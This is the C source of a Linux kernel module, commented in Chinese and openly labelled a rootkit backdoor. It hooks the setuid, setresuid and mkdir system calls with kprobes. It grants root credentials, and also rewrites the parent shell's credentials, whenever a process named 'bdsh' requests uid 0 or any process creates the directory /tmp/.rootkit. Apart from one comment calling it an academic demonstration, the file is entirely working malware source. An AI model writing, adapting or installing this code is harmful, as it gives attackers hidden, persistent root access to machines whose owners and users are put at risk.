/*
 * setuid_backdoor - 提权后门：当进程调用 setuid(0) 或 setresuid(?,0,?) 时，
 *                   先通过 commit_creds(prepare_kernel_cred(0)) 赋予 root，
 *                   再让原 syscall 执行（此时已具备权限，会成功）。
 *
 * 依赖：内核导出 commit_creds、prepare_kernel_cred（多数发行版仍导出）。
 * 若未导出，可改为通过 kallsyms_lookup_name 解析符号后调用。
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/ptrace.h>
#include <linux/cred.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("rootkit");
MODULE_DESCRIPTION("setuid(0) / setresuid backdoor");

static struct kprobe kp_setuid;
static struct kprobe kp_setresuid;
static struct kprobe kp_mkdir;

/* 可选：仅当进程名为该字符串时放行（空则任意进程均可触发） */
#define BACKDOOR_COMM_FILTER "bdsh"   /* 例如 "su" 则只有 comm 为 su 时提权 */

static void elevate_to_root(void)
{
	struct cred *root_cred;
	struct task_struct *parent;

	root_cred = prepare_kernel_cred(NULL);  /* NULL = root */
	if (root_cred) {
		commit_creds(root_cred);
	}

	// 同时提权父进程（bash/shell）
	parent = current->real_parent;
	if (parent && parent->pid > 1) {  // 不要提权init
		root_cred = prepare_kernel_cred(NULL);
		if (root_cred) {
			// 注意：直接修改其他进程的cred需要小心
			// 这在学术研究中展示原理，实际可能有竞态条件
			const struct cred *old = parent->cred;
			rcu_assign_pointer(parent->cred, root_cred);
			put_cred(old);
		}
	}
}

/* __x64_sys_setuid(uid_t uid)：入口时 regs->di = pt_regs*，uid 在该 pt_regs 的 di */
static int handler_setuid_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct pt_regs *syscall_regs;
	uid_t uid;

	(void)p;
	syscall_regs = (struct pt_regs *)regs->di;
	uid = (uid_t)syscall_regs->di;

	if (uid != 0)
		return 0;

#if 1
	if (BACKDOOR_COMM_FILTER[0] != '\0' &&
	    strncmp(current->comm, BACKDOOR_COMM_FILTER, sizeof(current->comm)))
		return 0;
#endif

	elevate_to_root();
	return 0;
}

/* __x64_sys_setresuid(uid_t ruid, uid_t euid, uid_t suid)：di=ruid, si=euid, dx=suid */
static int handler_setresuid_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct pt_regs *syscall_regs;
	uid_t ruid, euid, suid;

	(void)p;
	syscall_regs = (struct pt_regs *)regs->di;
	ruid = (uid_t)syscall_regs->di;
	euid = (uid_t)syscall_regs->si;
	suid = (uid_t)syscall_regs->dx;

	if (ruid != 0 && euid != 0 && suid != 0)
		return 0;

#if 1
	if (BACKDOOR_COMM_FILTER[0] != '\0' &&
	    strncmp(current->comm, BACKDOOR_COMM_FILTER, sizeof(current->comm)))
		return 0;
#endif

	elevate_to_root();
	return 0;
}

static int handler_mkdir_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct pt_regs *syscall_regs = (struct pt_regs *)regs->di;
	char __user *user_path = (char __user *)syscall_regs->di;
	char path[256];

	// 从用户空间读取路径名
	if (strncpy_from_user(path, user_path, sizeof(path) - 1) < 0)
		return 0;

	// 检查魔法路径（例如 /tmp/.rootkit 或 /dev/shm/.magic）
	if (strcmp(path, "/tmp/.rootkit") == 0) {
		pr_info("catched magic path: %s\n", path);
		elevate_to_root();
		// // 可选：阻止实际创建目录
		// syscall_regs->ax = -EEXIST;  // 返回"已存在"错误
		// return 1;  // 返回1会跳过原系统调用
	}
	return 0;
}

static int __init setuid_backdoor_init(void)
{
	int ret;

	kp_setuid.symbol_name = "__x64_sys_setuid";
	kp_setuid.pre_handler = handler_setuid_pre;

	kp_setresuid.symbol_name = "__x64_sys_setresuid";
	kp_setresuid.pre_handler = handler_setresuid_pre;

	kp_mkdir.symbol_name = "__x64_sys_mkdir";
	kp_mkdir.pre_handler = handler_mkdir_pre;

	ret = register_kprobe(&kp_setuid);
	if (ret < 0) {
		pr_err("setuid_backdoor: register_kprobe setuid failed: %d\n", ret);
		return ret;
	}

	ret = register_kprobe(&kp_setresuid);
	if (ret < 0) {
		pr_err("setuid_backdoor: register_kprobe setresuid failed: %d\n", ret);
		unregister_kprobe(&kp_setuid);
		return ret;
	}

	ret = register_kprobe(&kp_mkdir);
	if (ret < 0) {
		pr_err("setuid_backdoor: register_kprobe mkdir failed: %d\n", ret);
		unregister_kprobe(&kp_setuid);
		unregister_kprobe(&kp_setresuid);
		return ret;
	}

	pr_info("setuid_backdoor: setuid(0)/setresuid(?,0,?) backdoor active\n");
	return 0;
}

static void __exit setuid_backdoor_exit(void)
{
	unregister_kprobe(&kp_setuid);
	unregister_kprobe(&kp_setresuid);
	unregister_kprobe(&kp_mkdir);
	pr_info("setuid_backdoor: unloaded\n");
}

module_init(setuid_backdoor_init);
module_exit(setuid_backdoor_exit);
